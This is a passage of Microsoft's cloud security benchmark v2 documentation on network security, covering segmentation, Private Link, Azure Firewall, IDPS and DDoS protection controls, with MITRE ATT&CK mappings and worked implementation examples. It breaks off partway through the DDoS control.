---
source: https://learn.microsoft.com/security/benchmark/azure/mcsb-v2-network-security
read_on: 2026-12-16
checked_on: 2026-12-16
etag: "B0HQ46lue1Rba4S6JfJF/GceKOo="
last_modified: Fri, 04 Dec 2026 07:23:37 GMT
learn_updated_at: 2026-09-25T21:59:00.0000000Z
learn_canonical: https://learn.microsoft.com/en-us/security/benchmark/azure/mcsb-v2-network-security
sha256: 26af721617e902399c7fb7c8143532efef07609a147c85af8819b47e860b65cf
fetcher: baseline_fetch/2
licence: Microsoft Learn text, CC BY 4.0, copied as Learn gave it except that spaces its markdown dropped at bold, link and line-break boundaries are put back, attribution: Microsoft. Read on the date above.
---
# Microsoft cloud security benchmark v2 - Network Security

Note

This article contains recommended guidance and is not intended to serve as a certification standard, compliance attestation, or statement of required controls. The content was last reviewed on December 1, 2025, and might not reflect the latest developments in network security and segmentation practices.

Network security protects cloud workloads from threats like unauthorized access, data breaches, and service disruption by controlling traffic at multiple boundaries. Unlike traditional perimeter-focused defenses, modern cloud environments demand defense-in-depth strategies with segmentation, private connectivity, and edge protection to address dynamic attack surfaces including exposed services, lateral movement pathways, and command-and-control channels. Organizations implementing comprehensive network controls maintain secure-by-default environments, while those neglecting these controls face unrestricted lateral movement and prolonged exposure to threats.

Here are the three core pillars of the Network Security security domain.

**Secure network boundaries:** Enforce strict controls at network edges and between segments through multi-layered defense-in-depth incorporating firewalls, DDoS protection, web application firewalls, and private connectivity, following the principle of least privilege to deny unauthorized traffic by default.

Related controls:

- NS-2: Secure cloud native services with network controls
- NS-3: Deploy firewall at the edge of enterprise network
- NS-5: Deploy DDoS protection
- NS-6: Deploy web application firewall
- NS-9: Connect on-premises or cloud network privately

**Apply network isolation:** Divide networks into isolated segments aligned with enterprise segmentation strategy and risk levels to limit threat spread, reduce attack surface, and prevent unauthorized lateral movement.

Related controls:

- NS-1: Establish network segmentation boundaries

**Monitor and respond:** Maintain continuous visibility into network activity through comprehensive monitoring, intrusion detection, and protocol security to identify suspicious behavior, policy violations, and active threats rapidly.

Related controls:

- NS-4: Deploy intrusion detection/intrusion prevention systems (IDS/IPS)
- NS-8: Detect and disable insecure services and protocols
- NS-10: Ensure Domain Name System (DNS) security

## NS-1: Establish network segmentation boundaries

*Azure Policy:* See [Azure built-in policy definitions: NS-1](mcsb-v2-controls-policy-mapping#ns-1).

### Security principle

Network segmentation involves dividing a network into smaller, isolated segments to control and limit the flow of traffic between cloud resources to reduce blast radius.

Design your network segmentation to ensure that your virtual network deployment aligns with your enterprise segmentation strategy and different risk levels. Common segmentation strategy includes:

- Separate Corpnet with Application networks
- Separate Application networks
- Separate Production and Test Environment networks

Refer to Azure Well-Architected Framework to learn more about key strategies for network segmentation:

- [Azure segmentation strategy](/en-us/azure/well-architected/security/segmentation)

### Risk to mitigate

Without network segmentation boundaries, organizations face unrestricted lateral movement enabling attackers to traverse network infrastructures and compromise high-value assets.

- **Flat network exposure:** Absence of segmentation enables unrestricted lateral movement, allowing adversaries to compromise high-value assets by traversing a non-partitioned network topology.
- **Privilege escalation pathways:** Inadequate boundaries permit unauthorized access vectors, facilitating escalation of user privileges through access to sensitive subnetworks and workloads.
- **Malware propagation:** Insufficient segmentation allows rapid spread of malicious code such as ransomware across interconnected nodes, amplifying the attack surface and operational impact.
- **East-west traffic blindness:** Unrestricted inter-segment traffic hampers anomaly detection and incident response, reducing visibility into internal threat movements and complicating forensic analysis.

### MITRE ATT&CK

- **Initial Access (TA0001):** unauthorized access to networks and exposed services (e.g., T1190 - Exploit Public-Facing Application).
- **Lateral Movement (TA0008):** attack pivoting by VNets and non-restricted inter-subnet traffic (e.g., T1021 - Remote Services).
- **Exfiltration (TA0010):** data exfiltration by non-restricted outbound traffic for unauthorized data transfers to external servers (e.g., T1041 - Exfiltration Over C2 Channel).
- **Command and Control (TA0011):** malware propagation by communication with malicious IPs or domains via firewall rules and threat intelligence (e.g., T1071 - Application Layer Protocol).

### NS-1.1: Create segmentation using VNet and subnets

Virtual network isolation establishes fundamental security boundaries within cloud environments, enabling organizations to separate workloads by trust level, organizational unit, or application grouping. This approach prevents unrestricted lateral movement and reduces blast radius when breaches occur, aligning network architecture with enterprise segmentation strategies and zero-trust principles.

Implement virtual network segmentation by creating isolated network boundaries and subdivisions:

- **Design VNet topology based on segmentation strategy:** Create [virtual networks](/en-us/azure/virtual-network/concepts-and-best-practices) aligned with trust zones, organizational units, or application groupings defined in your enterprise segmentation strategy, ensuring each VNet represents a distinct security boundary.
- **Isolate high-risk workloads:** Identify workloads requiring strict isolation (e.g., production databases, payment processing systems) and deploy them into dedicated, isolated VNets to minimize exposure and prevent cross-contamination.
- **Create subnets for granular segmentation:** Within each VNet, [create distinct non-overlapping subnets](/en-us/azure/virtual-network/virtual-network-manage-subnet) to further segment the network based on application tiers (e.g., web tier, application tier, database tier) or functional requirements, enabling more precise traffic control and micro-segmentation.

### NS-1.2: Restrict network traffic using NSG

Network security groups enforce traffic filtering at the subnet and network interface level, enabling precise control over communication flows between network segments and external networks. By implementing deny-by-default policies with explicit allow rules, organizations ensure only authorized traffic traverses network boundaries, preventing unauthorized access and reducing attack surface.

Implement network traffic restriction using NSG rules:

- **Identify communication requirements:** Analyze resources in each VNet to understand their north-south (external) and east-west (internal) traffic communication needs, documenting required ports, protocols, source addresses, and destination addresses for legitimate business functions.
- **Define explicit allow and deny rules:** For well-defined applications (e.g., three-tier architectures), use the "deny by default, permit by exception" approach to [create NSG rules](/en-us/azure/virtual-network/tutorial-filter-network-traffic) based on port, protocol, source IP address, and destination IP address, explicitly allowing only necessary traffic while denying all other communications.
- **Use application security groups for complex scenarios:** When many applications and endpoints interact, simplify NSG rule management by using application security groups (ASGs) to group resources logically (e.g., web servers, database servers), then define NSG rules based on these groups rather than explicit IP addresses, improving maintainability and reducing configuration complexity.
- **Monitor and optimize with flow logs:** Enable [virtual network flow logging](/en-us/azure/network-watcher/vnet-flow-logs-overview) to monitor traffic allowed or denied by NSG rules, identifying frequently denied traffic that may indicate misconfiguration or frequently allowed traffic that could inform rule optimization and reduce logging noise.

### Implementation example

An organization needed to secure a multi-tier application with separate production, development, and testing environments while preventing unauthorized lateral movement and external access.

**Challenge:** The organization had a three-tier application (web, application, database) with all resources in a single large network segment, allowing unrestricted communication between all tiers and environments. This created significant security risks including potential lateral movement between production and non-production, unrestricted internet access from database servers, and inability to isolate high-risk workloads.

**Solution approach:**

- **VNet segmentation by environment:** Created separate virtual networks for production (10.0.0.0/16), development (10.1.0.0/16), and testing (10.2.0.0/16) environments, establishing network isolation boundaries that prevent cross-environment access and limit blast radius of potential breaches.
- **Subnet segmentation by tier:** Within the production VNet, created distinct non-overlapping subnets for each application tier - web tier (10.0.1.0/24), application tier (10.0.2.0/24), and database tier (10.0.3.0/24) - enabling granular traffic control between tiers.
- **NSG rules for north-south traffic control:** Configured NSG rules to deny all inbound traffic from internet (0.0.0.0/0) to internal subnets and restrict outbound internet access to only trusted destinations, with specific rules allowing only necessary external connections for web tier while blocking all internet access from database tier.
- **NSG rules for east-west traffic control:** Implemented deny-by-default policies with explicit allow rules between tiers - web tier allowed outbound to application tier on required ports only, application tier allowed outbound to database tier on port 1433 (SQL) only, and database tier denied all other inbound traffic except from application tier subnet.
- **Remote management access:** Restricted remote management ports (RDP 3389/TCP, SSH 22/TCP) to accept connections only from trusted bastion host subnet (10.0.0.0/26), eliminating direct internet access to management interfaces.

**Outcome:** The organization eliminated unrestricted lateral movement between application tiers and environments, significantly reduced attack surface by removing direct internet access from backend systems, and established enforceable network boundaries aligned with zero-trust principles. Flow logs enabled continuous monitoring of allowed and denied traffic for ongoing optimization and security posture validation.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-7, SC-32, AC-4, CM-7
- **PCI-DSS v4:** 1.2.1, 1.3.1, 1.4.1
- **CIS Controls v8.1:** 12.1, 12.2, 12.6
- **NIST CSF v2.0:** PR.IR-01, PR.AC-05
- **ISO 27001:2022:** A.8.20, A.8.21
- **SOC 2:** CC6.1, CC6.6

## NS-2: Secure cloud native services with network controls

*Azure Policy:* See [Azure built-in policy definitions: NS-2](mcsb-v2-controls-policy-mapping#ns-2).

### Security principle

Use service native features to secure network access to the resources to avoid and reduce the exposure of the resources to the untrusted network. These features include:

- Establish private access points for resources to avoid the exposure of network traffic going through the public network.
- Deploy the resource into virtual networks where you can restrict the VNet to establish a private access point for the service.
- Configure service native firewalls to restrict the inbound traffic or disable the public network access.

Note: In addition to the basic network access control and traffic filtering, you should also use threat detection capabilities to monitor services such as DNS (NS-10) to detect the possible data exfiltration.

### Risk to mitigate

Threat actors exploit publicly exposed cloud services to conduct data exfiltration, application-layer attacks, and traffic interception.

- **Data exfiltration through public endpoints:** Attackers exploit publicly accessible storage accounts, databases, or APIs to exfiltrate sensitive data by establishing unauthorized connections to exposed endpoints, bypassing network segmentation controls and enabling large-scale data theft.
- **Application-layer attacks against public endpoints:** Distributed Denial of Service (DDoS) attacks, SQL injection, and other application exploits target publicly exposed web services, APIs, and databases, overwhelming resources or exploiting vulnerabilities to cause service disruption or data compromise.
- **Man-in-the-middle attacks:** Attackers intercept traffic flowing over public networks to publicly exposed services, capturing credentials, session tokens, or sensitive data transmitted without adequate encryption or private connectivity, enabling account takeover or data theft.

### MITRE ATT&CK

- **Initial Access (TA0001):** unauthorized access by public internet exposure of cloud services (e.g., cloud storage services, database services), exploit targeting public endpoints (e.g., T1190 - Exploit Public-Facing Application).
- **Exfiltration (TA0010):** data exfiltration by routing traffic over private virtual network connections, reducing the risk of data leakage to external servers (e.g., T1041 - Exfiltration Over C2 Channel).
- **Lateral Movement (TA0008):** attacker pivoting services within virtual networks, unauthorized access between cloud resources (e.g., T1021 - Remote Services).

### NS-2.1: Use Private Link for service connection

Private connectivity eliminates public internet exposure for cloud services by establishing direct network paths within your virtual infrastructure. Private Link creates private endpoints with dedicated IP addresses inside your virtual networks, ensuring traffic to cloud services never traverses the public internet while maintaining DNS-based access patterns. This approach significantly reduces attack surface and prevents data exfiltration through publicly accessible endpoints.

Implement private connectivity for cloud services through these steps:

- **Deploy private endpoints for supported services:** Create [private endpoints](/en-us/azure/private-link/private-endpoint-overview) within your virtual network for Azure resources [supporting Private Link](/en-us/azure/private-link/availability) (e.g., Azure Storage, Azure SQL Database, Azure Key Vault), establishing private IP addresses (e.g., 10.0.2.4) accessible only from your VNet.
- **Configure private DNS zones:** Create Azure Private DNS zones to override public DNS resolution, ensuring fully qualified domain names (FQDNs) like mystorageaccount1.blob.core.windows.net resolve to private IP addresses within your VNet rather than public endpoints, maintaining seamless connectivity for applications using FQDN-based access.
- **Disable public access:** Configure service-level settings to disable public network access entirely once private endpoints are deployed, ensuring all traffic flows exclusively through private connectivity without fallback to public endpoints.

**Note:** Certain Azure services may also allow private communication through the [service endpoint](/en-us/azure/virtual-network/vnet-integration-for-azure-services#compare-private-endpoints-and-service-endpoints) feature, though Azure Private Link is recommended for secure and private access to services hosted on Azure platform. For deployments such as web services hosted on Azure VMs, avoid assigning public IPs directly to VMs unless strongly justified; instead, use Azure Application Gateway or Azure Load Balancer as the front-end for service access.

### NS-2.2: Deploy service into VNet

Virtual network integration enables cloud services to operate within private network boundaries, establishing direct connectivity to VNet-hosted resources without public internet exposure. By deploying services into virtual networks, organizations gain granular control over network traffic through security groups and route tables while maintaining service isolation from external threats.

Deploy services with VNet integration where supported:

- **Deploy services into virtual networks:** For services supporting VNet integration (e.g., Azure App Service, Azure Functions, Azure Container Instances), configure deployment into new or existing virtual networks, specifying appropriate subnets aligned with your segmentation strategy and enabling private communication with other VNet resources.
- **Configure network security controls:** Apply network security group (NSG) rules to the service's subnet to restrict inbound and outbound traffic, implementing least-privilege access by allowing only necessary communication to specific destinations (e.g., database subnets, storage endpoints) while denying all other traffic.

### NS-2.3: Configure service native firewall

Service-level firewalls provide defense-in-depth protection by restricting network access at the resource level, complementing network-layer controls with application-specific security boundaries. These native firewall capabilities enable organizations to limit exposure to specific IP ranges or virtual networks while completely disabling public access when appropriate, reducing attack surface without requiring complex network topology changes.

Configure service firewalls to restrict access:

- **Enable service firewall features:** For services supporting native firewalls (e.g., Azure Storage, Azure SQL Database, Azure Key Vault), enable firewall functionality either during resource creation or on existing resources to control which networks can access the service.
- **Define IP-based or VNet-based rules:** Configure firewall rules to allow access only from specific public IP ranges (e.g., corporate office networks) or specific Azure virtual network subnets, implementing least-privilege access by denying all other sources.
- **Disable public access when possible:** When services require access only from private networks, use the toggle option to completely disable public network access, ensuring the service is unreachable from the internet regardless of IP-based rules.

### NS-2.4: Use Network Security Perimeter for PaaS resource isolation

Network Security Perimeter establishes a logical network boundary around multiple PaaS resources, enabling secure service-to-service communication within an explicit trusted perimeter while preventing unauthorized data exfiltration. Unlike per-resource controls, Network Security Perimeter provides a unified security boundary allowing intra-perimeter communication without individual access rules while blocking external access by default.

Implement Network Security Perimeter to secure PaaS resources:

- **Create and associate resources:** Establish a [network security perimeter](/en-us/azure/private-link/network-security-perimeter-concepts) and add [supported PaaS resources](/en-us/azure/private-link/network-security-perimeter-concepts#onboarded-private-link-resources) (Azure Storage, SQL Database, Key Vault, Event Hubs, Cosmos DB) through resource associations, enabling intra-perimeter communication where associated resources can freely communicate.
- **Configure access modes and rules:** Start with Transition mode to understand access patterns before transitioning to Enforced mode for maximum protection. Define explicit inbound and outbound access rules using IP addresses, subscriptions, or FQDNs to control traffic outside the perimeter while maintaining default-deny posture.
- **Enable monitoring and Private Link integration:** Configure [diagnostic logs](/en-us/azure/private-link/network-security-perimeter-diagnostic-logs) to capture access attempts and policy violations. Private endpoint traffic is automatically allowed into the perimeter, complementing VNet-to-PaaS connectivity with perimeter-level data exfiltration controls.

### Implementation example

An organization needed to secure backend database and storage resources while enabling access from application services without exposing resources to the public internet.

**Challenge:** The organization had Azure SQL Database and Azure Storage accounts with default public endpoints, making them accessible from the internet and creating significant data exfiltration risks. Application services were deployed with public IPs and lacked VNet integration, preventing private network-based access controls. Service-level firewalls were not configured, allowing unrestricted access from any source once authentication succeeded.

**Solution approach:**

- **Private Link endpoints for PaaS services:** Deployed [private endpoints](/en-us/azure/private-link/private-endpoint-overview) for Azure SQL Database (assigned private IP 10.0.2.4) and Azure Storage account (assigned private IP 10.0.2.5) within a dedicated private endpoint subnet (10.0.2.0/24), establishing private connectivity that routes traffic over the Azure backbone network without internet exposure.
- **Private DNS zones for name resolution:** Created [Azure Private DNS zones](/en-us/azure/dns/private-dns-overview) to override public DNS resolution, ensuring application FQDNs (e.g., mysqldb.database.windows.net, mystorageaccount.blob.core.windows.net) resolve to private IPs within the VNet rather than public endpoints, maintaining seamless connectivity for applications using FQDN-based access.
- **VNet integration for application services:** Configured [VNet integration](/en-us/azure/app-service/overview-vnet-integration) for Azure App Service, deploying the application into an application subnet (10.0.1.0/24) to enable direct communication with private endpoints without requiring public IP addresses or internet routing.
- **Service native firewalls:** Enabled [service-level firewalls](/en-us/azure/storage/common/storage-network-security) on Azure Storage to restrict access to specific VNet subnets (application subnet 10.0.1.0/24) and trusted Microsoft services, while completely disabling public network access at the service level for Azure SQL Database to enforce private-only connectivity.
- **NSG rules for defense-in-depth:** Applied NSG rules to the application subnet allowing outbound traffic only to the private endpoint subnet (10.0.2.0/24) on required ports (443 for Storage, 1433 for SQL), implementing least-privilege access control that complements service-level protections.

**Outcome:** The organization eliminated public internet exposure for backend resources, significantly reducing data exfiltration risks and attack surface. Private connectivity ensured all traffic between applications and data services remained on the Azure backbone network without traversing the public internet, while layered controls (Private Link, DNS zones, service firewalls, NSGs) provided defense-in-depth protection aligned with zero-trust principles.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-7(4), SC-7(5), AC-4(21)
- **PCI-DSS v4:** 1.3.1, 1.3.2, 1.4.2
- **CIS Controls v8.1:** 12.4, 12.7
- **NIST CSF v2.0:** PR.AC-05, PR.DS-05
- **ISO 27001:2022:** A.8.20, A.8.22
- **SOC 2:** CC6.1, CC6.6

## NS-3: Deploy firewall at the edge of enterprise network

*Azure Policy:* See [Azure built-in policy definitions: NS-3](mcsb-v2-controls-policy-mapping#ns-3).

### Security principle

Use firewall at the network edge to perform advanced filtering on network traffic to and from external networks, such as the internet, and between internal network segments.

At a minimum, firewall policy should include:

- Block known bad IP addresses and sites.
- Restrict high-risk protocols, such as remote management protocols and intranet protocols at edge networks to prevent unauthorized access or lateral movement.
- Enforce application rules to allow only approved external destinations and block unauthorized or risky sites.

### Risk to mitigate

Adversaries exploit vulnerabilities exposed to public or untrusted networks through accessible protocols, malicious domains, and weak network controls.

- **Unauthorized access via exposed protocols:** Publicly accessible protocols like RDP (TCP 3389) or SMB (TCP 445) enable attackers to gain unauthorized entry, compromising system integrity through exploits such as brute-force or CVE-targeted attacks.
- **Malware and phishing via malicious domains/IPs:** Malicious domains and IPs facilitate malware delivery or phishing campaigns, endangering endpoints and sensitive data through command-and-control or social engineering attacks.
- **Data exfiltration through unrestricted outbound traffic:** Uncontrolled egress to unapproved destinations allows adversaries to exfiltrate sensitive data, risking breaches and compliance violations via covert channels like HTTPS POSTs.
- **Lateral movement due to poor segmentation:** Insufficient network segmentation permits attackers to pivot internally, exploiting inter-segment traffic (e.g., SMB, Kerberos) to propagate from compromised systems.
- **Vulnerabilities from untrusted applications/URLs:** Access to risky or untrusted URLs and applications increases exposure to exploits, elevating incident risks and non-compliance with regulatory standards.

### MITRE ATT&CK

- **Initial Access (TA0001):** unauthorized access to high-risk protocols (e.g., RDP/TCP 3389, SSH/TCP 22) or malicious domains (e.g., T1190 - Exploit Public-Facing Application).
- **Command and Control (TA0011):** malware connecting to malicious IPs/domains (e.g., T1071 - Application Layer Protocol).
- **Exfiltration (TA0010):** unauthorized data transfers via outbound traffic to unapproved destinations (e.g., T1041 - Exfiltration Over C2 Channel).
- **Lateral Movement (TA0008):** inhibits internal pivoting through unfiltered inter-segment traffic (e.g., SMB/TCP 445, Kerberos/TCP 88) (e.g., T1021 - Remote Services).

### NS-3.1: Prepare for Azure Firewall Deployment

Azure Firewall deployment requires proper network topology enabling centralized traffic inspection across network boundaries. Hub-and-spoke architectures position the firewall at the network core, routing all spoke traffic through a central inspection point while user-defined routes ensure traffic flow follows intended paths. This preparation establishes the foundation for comprehensive edge protection and inter-segment filtering.

Prepare network infrastructure for Azure Firewall deployment:

- **Set up hub/spoke virtual network topology:** Deploy Azure Firewall in a [hub VNet](/en-us/azure/virtual-network-manager/tutorial-create-secured-hub-and-spoke) to centrally manage and secure traffic across multiple spoke VNets hosting application workloads, establishing a single enforcement point for network security policies.
- **Join spoke virtual networks:** Use [VNet peering](/en-us/azure/virtual-network/virtual-network-peering-overview) to connect each spoke VNet to the hub VNet where Azure Firewall is deployed, enabling communication between spokes through the hub while maintaining network isolation.
- **Configure user-defined routes (UDRs):** Create [route tables](/en-us/azure/virtual-network/virtual-networks-udr-overview#custom-routes) directing network traffic from spoke VNets through Azure Firewall in the hub network, including routes for internet egress (0.0.0.0/0) and optionally inter-spoke traffic if spoke-to-spoke communication requires inspection.

### NS-3.2: Deploy Azure Firewall with appropriate policies

Azure Firewall provides stateful application-layer traffic filtering with centralized policy management across enterprise network segments. By combining network rules, application rules, and threat intelligence, firewalls inspect traffic flows at multiple layers while URL filtering and TLS inspection enable granular control over HTTP/HTTPS communications. Proper policy design balances security requirements with operational needs through structured rule hierarchies and category-based filtering.

Deploy and configure Azure Firewall with comprehensive policies:

- **Deploy Azure Firewall in hub VNet:** Deploy Azure Firewall (Standard or Premium tier based on features needed) in the hub VNet, assigning both public IP addresses for internet-bound traffic and private IP addresses for internal routing from spoke VNets.
- **Create firewall policies with filtering rules:** Define [Azure Firewall policies](/en-us/azure/firewall/firewall-azure-policy) containing network rules (IP/port-based filtering), application rules (FQDN-based filtering), and threat intelligence rules, organizing rules into collections based on security requirements (e.g., allow business-critical services, block malicious IPs, deny risky categories).
- **Configure URL filtering for HTTP/HTTPS traffic:** Implement [FQDN-based application rules](/en-us/azure/firewall/sql-fqdn-filtering) to allow or deny specific domains (e.g., allow \*.microsoft.com, deny \*.torrent) and configure [category-based filtering](/en-us/azure/firewall/web-categories) to block entire website categories (e.g., Hacking, Social Media) while allowing work-related categories.
- **Enable TLS inspection for advanced filtering:** For Premium tier deployments, enable [TLS inspection](/en-us/azure/firewall/premium-features#tls-inspection) by uploading certificates to Azure Key Vault, allowing the firewall to decrypt, inspect, and re-encrypt HTTPS traffic for deeper URL filtering and threat detection beyond SNI-based inspection.

### Implementation example

An organization with multiple application workloads across different spoke VNets needed centralized network security inspection for all internet-bound traffic and inter-spoke communications while preventing access to malicious domains and unauthorized website categories.

**Challenge:** The organization had workloads deployed in separate spoke VNets with direct internet access, creating inconsistent security policies and inability to centrally inspect traffic. Each spoke had its own NSG rules, leading to policy drift and security gaps. There was no visibility into outbound connections to potentially malicious domains, no ability to block risky website categories (social media, file sharing), and no inspection of HTTPS traffic content. Inter-spoke traffic flowed freely without inspection, enabling potential lateral movement after compromise.

**Solution approach:**

- **Hub-and-spoke topology with centralized firewall:** Deployed [Azure Firewall Premium](/en-us/azure/firewall/premium-features) in a hub VNet (10.0.0.0/16) with dedicated AzureFirewallSubnet (10.0.1.0/26, firewall private IP 10.0.1.4), establishing a single enforcement point for all network traffic inspection and policy management.
- **VNet peering for spoke connectivity:** Used [VNet peering](/en-us/azure/virtual-network/virtual-network-peering-overview) to connect application spoke VNet (10.1.0.0/16) and database spoke VNet (10.2.0.0/16) to the hub VNet, enabling centralized traffic routing through the firewall.
- **User-defined routes for traffic steering:** Created [route tables](/en-us/azure/virtual-network/virtual-networks-udr-overview#custom-routes) in each spoke VNet redirecting all internet-bound traffic (0.0.0.0/0) and inter-spoke traffic to the Azure Firewall private IP (10.0.1.4), forcing all egress through the central inspection point.
- **Firewall policies with multi-layer filtering:** Defined comprehensive [Azure Firewall policies](/en-us/azure/firewall/firewall-azure-policy) including network rules (allow DNS UDP/53 to Azure DNS, deny all other protocols by default), application rules (allow business-critical FQDNs like \*.microsoft.com, deny file-sharing domains like \*.torrent), and threat intelligence rules (block known malicious IPs from Microsoft Defender threat feeds).
- **URL filtering and category-based blocking:** Implemented [FQDN-based application rules](/en-us/azure/firewall/sql-fqdn-filtering) for precise domain control and [category-based filtering](/en-us/azure/firewall/web-categories) to block entire website categories (Hacking, Social Media, Gambling) while allowing work-related categories (Business/Economy, Technology/Internet), enforcing acceptable use policies at the network edge.
- **TLS inspection for HTTPS traffic:** Enabled [TLS inspection](/en-us/azure/firewall/premium-features#tls-inspection) with certificates stored in Azure Key Vault, allowing the firewall to decrypt, inspect, and re-encrypt HTTPS traffic for deeper URL filtering and threat detection beyond SNI-based inspection, while excluding sensitive banking domains from decryption per compliance requirements.

**Outcome:** The organization established centralized visibility and control over all internet-bound and inter-spoke traffic, eliminating policy drift and security blind spots. TLS inspection enabled detection of threats hidden in encrypted HTTPS traffic, while category-based filtering substantially reduced exposure to risky web content. The hub-and-spoke architecture provided a scalable, consistent security posture across all workloads with unified policy management and comprehensive threat protection.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-7, SC-7(5), AC-4, SI-4(4)
- **PCI-DSS v4:** 1.2.1, 1.3.1, 1.4.1, 1.4.2
- **CIS Controls v8.1:** 9.2, 9.3, 13.1
- **NIST CSF v2.0:** PR.AC-05, PR.PT-04, DE.CM-01
- **ISO 27001:2022:** A.8.20, A.8.22
- **SOC 2:** CC6.1, CC6.6, CC7.2

## NS-4: Deploy intrusion detection/intrusion prevention systems (IDS/IPS)

### Security principle

Use network intrusion detection and intrusion prevention systems (IDS/IPS) to inspect the network and payload traffic to and from your workload or virtual networks. Ensure that IDS/IPS is always tuned to provide high-quality alerts to your SIEM solution.

Note: For more in-depth host level detection and prevention capability, use host-based IDS/IPS or a host-based endpoint detection and response (EDR) solution in conjunction with the network IDS/IPS.

### Risk to mitigate

Adversaries exploit vulnerabilities in protocols, applications, and internal traffic to execute malicious activities.

- **Protocol exploits:** Vulnerabilities in protocols like RDP (TCP 3389) or HTTP/HTTPS (TCP 80/443) enable unauthorized access or system compromise through exploits such as CVE-targeted attacks.
- **Command-and-control (C2) communications:** Malicious servers establish control over compromised devices via DNS queries or IP-based callbacks, facilitating persistent exploitation or malware propagation.
- **Application exploits:** Attacks like SQL injection, cross-site scripting (XSS), or buffer overflows target application vulnerabilities to steal data or execute arbitrary code.
- **Lateral movement:** Anomalous internal traffic, such as SMB (TCP 445) enumeration or Kerberos (TCP 88) ticket abuse, signals attacker pivoting within the network.
- **Data exfiltration:** Unauthorized data transfers occur over encrypted channels (e.g., HTTPS POSTs) or high-volume egress, using obfuscation to evade detection.

### MITRE ATT&CK

- **Initial Access (TA0001):** unauthorized intrusions via exploits targeting network vulnerabilities (e.g., T1190 - Exploit Public-Facing Application).
- **Execution (TA0002):** malicious code execution from vulnerability exploits or C2 payloads (e.g., T1059 - Command and Scripting Interpreter).
- **Command and Control (TA0011):** malware C2 communications by utilizing DNS queries or IP-based callbacks (e.g., T1071 - Application Layer Protocol).
- **Lateral Movement (TA0008):** anomalous internal traffic (e.g., SMB enumeration) indicative of pivoting (e.g., T1021 - Remote Services).
- **Exfiltration (TA0010):** unauthorized data transfers over encrypted or obfuscated channels (e.g., T1041 - Exfiltration Over C2 Channel).

### NS-4.1: Deploy Azure Firewall Premium for IDPS

Intrusion detection and prevention systems provide signature-based threat identification by matching network traffic patterns against known attack signatures, enabling real-time blocking of exploit attempts and malicious communications. Azure Firewall Premium's IDPS capability offers continuously updated signature libraries covering exploits, malware, command-and-control, and phishing categories while supporting both alert-only and prevention modes. Proper signature selection and tuning ensures high-fidelity detection while minimizing false positives.

Deploy and configure IDPS through Azure Firewall Premium:

- **Deploy Azure Firewall Premium:** Deploy [Azure Firewall Premium](/en-us/azure/firewall/premium-features#idps-signature-rules) with Premium Policy in your hub VNet to enable IDPS capabilities alongside other advanced features like TLS inspection and URL filtering.
- **Select IDPS signature rules:** Choose [IDPS signature rules](/en-us/azure/firewall/idps-signature-categories) from the signature library based on threat priorities, starting with high-severity signatures in critical categories like "Malware," "Exploits," and "Phishing" that align with your organization's threat profile and risk tolerance.
- **Configure IDPS mode:** Set the IDPS mode to Alert mode initially for testing and tuning to observe signature matches without blocking traffic, then transition to Alert and Deny mode for production environments to actively prevent detected threats while maintaining alerting for security monitoring.
- **Fine-tune signatures:** Adjust individual signature rules based on operational experience, disabling or lowering the priority of signatures generating excessive false positives while ensuring high-priority signatures remain active, optimizing the signal-to-noise ratio for security operations teams.

### Implementation example

An organization needed to protect critical infrastructure from known exploits and zero-day attacks while maintaining visibility into threat activity without disrupting legitimate business operations.

**Challenge:** The organization operated a multi-tier web application processing financial transactions with no signature-based threat detection beyond basic firewall rules. Security teams lacked visibility into exploit attempts targeting application servers, had no capability to detect command-and-control communications, and experienced false positive alerts from generic IDS solutions requiring extensive tuning.

**Solution:**

- **Azure Firewall Premium with IDPS:** Deployed [Azure Firewall Premium](/en-us/azure/firewall/premium-features#idps-signature-rules) in hub VNet enabling IDPS capabilities alongside TLS inspection and URL filtering, establishing centralized signature-based threat detection for all spoke VNet traffic.
- **Signature rule selection:** Selected high-severity [IDPS signatures](/en-us/azure/firewall/idps-signature-categories) from critical categories including Malware (Cobalt Strike, Metasploit, ransomware C2), Exploits (PaperCut CVE-2023-27350, Log4Shell, ProxyShell), Phishing (credential harvesting), and Command-and-Control patterns.
- **Alert mode and tuning:** Configured IDPS in Alert mode for initial testing to observe signature matches without blocking traffic, analyzing alerts to identify false positives from legitimate DevOps tools and partner API calls, then created signature exceptions for known-good scenarios while keeping high-priority CVE signatures active.
- **Prevention mode transition:** Transitioned IDPS to Alert and Deny mode for production after validation, actively blocking detected threats including PaperCut exploitation attempts, Log4Shell attacks, and C2 communications.
- **Sentinel integration:** Configured [diagnostic logs](/en-us/azure/firewall/firewall-diagnostics) to Log Analytics, created Sentinel analytics rules correlating IDPS detections with authentication events, and established automated incident creation for high-severity alerts.

**Outcome:** Exploitation attempts were successfully blocked preventing remote code execution. Critical vulnerability exploitation was eliminated before compromise occurred. False positive rates decreased substantially while maintaining comprehensive CVE coverage. Security teams achieved rapid alert review and incident response, establishing continuous threat visibility with actionable intelligence for proactive defense.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SI-4, SI-4(4), SI-4(5), SC-7(5)
- **PCI-DSS v4:** 11.4.1, 11.4.2, 1.4.1
- **CIS Controls v8.1:** 13.2, 13.6, 13.7
- **NIST CSF v2.0:** DE.CM-01, DE.CM-04, DE.CM-07
- **ISO 27001:2022:** A.8.16, A.8.22, A.5.24
- **SOC 2:** CC6.1, CC7.2

## NS-5: Deploy DDoS protection

*Azure Policy:* See [Azure built-in policy definitions: NS-5](mcsb-v2-controls-policy-mapping#ns-5).

### Security principle

Deploy DDoS protection across various tiers to effectively mitigate attacks targeting different services and protocols at both the network and application layers.

### Risk to mitigate

Threat actors attack networks, servers, or applications using overwhelming malicious traffic to cause service disruption.

- **Volumetric attacks (network flooding):** Attackers flood network interfaces with massive traffic volumes (e.g., millions of packets per second) to exhaust bandwidth, router processing capacity, or load balancer resources, causing service unavailability. Examples include UDP floods, ICMP floods, or amplified DNS reflection attacks leveraging protocols like NTP or SSDP.
- **Protocol attacks (state exhaustion):** Attackers exploit Layer 3/4 protocol vulnerabilities to deplete stateful resources, such as TCP connection tables or firewall session states. Common techniques include TCP SYN floods, which overwhelm servers with half-open connections, or ACK floods targeting stateful devices.
- **Resource layer attacks (application overload):** Limited Layer 7 attacks, such as HTTP GET/POST floods, target application resources (e.g., CPU, memory, or database connections) to overwhelm web servers or APIs. These attacks aim to exhaust compute resources, causing latency spikes or outages.
